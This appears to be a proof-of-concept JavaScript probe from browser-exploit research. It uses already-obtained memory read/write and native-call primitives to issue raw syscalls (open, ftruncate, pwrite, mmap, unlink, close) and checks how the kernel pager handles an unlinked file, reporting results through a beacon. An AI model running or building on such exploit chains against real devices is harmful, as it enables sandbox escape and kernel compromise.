// probe270 — pager read of a never-faulted page on an unlinked/closed inode.
// R0: open
// R1: ftruncate 0x2000; write 0x42 to page 0 ONLY (page 1 stays a hole and is
//     never faulted).
// R2: mmap(MAP_FIXED @0x30000000, 0x2000, RW, SHARED); unlink; close.
// finish: read_memory(0x30001000, 0x20) -> the pager must read page 1 from the
//         unlinked inode (a hole -> zeros). This page was never resident.
const P270_PATH = '/user/system/webkit/webbrowser/p270_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);
const P270_MAP = 0x30000000;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P270_path = 0, P270_buf = 0;
let P270_fd = -1, P270_mmap = -2, P270_unlink = -2, P270_close = -2;

function P270_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P270_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P270_path = P270_str(P270_PATH);
  P270_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P270_buf + i, 0x42);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P270_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P270_prev(1);
    P270_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P270_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P270_fd, P270_buf, 0x100, 0], tag: 'pw0' }, // page 0 only
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P270_fd;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [P270_MAP, 0x2000, 3, 0x11, fd, 0], tag: 'mmap' },
    { rax: 10, address: t.syscall_wrapper, args: [P270_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  P270_mmap = g(1); P270_unlink = g(2); P270_close = g(3);
  let p0 = '', p1 = '', rerr = '';
  try {
    const b0 = read_memory(P270_MAP, 0x10, 'P270_P0');
    for (let i = 0; i < 0x10; i++) p0 += ('0' + b0[i].toString(16)).slice(-2);
  } catch (e) { rerr += 'p0:' + String((e && e.message) || e).slice(0, 20); }
  try {
    const b1 = read_memory(P270_MAP + 0x1000, 0x10, 'P270_P1'); // hole page, never faulted
    for (let i = 0; i < 0x10; i++) p1 += ('0' + b1[i].toString(16)).slice(-2);
  } catch (e) { rerr += ' p1:' + String((e && e.message) || e).slice(0, 20); }
  beacon('P270', `mmap=0x${P270_mmap.toString(16)}|unlink=${P270_unlink}|close=${P270_close}|p0=${p0}|p1=${p1}|rerr=${rerr}`);
}
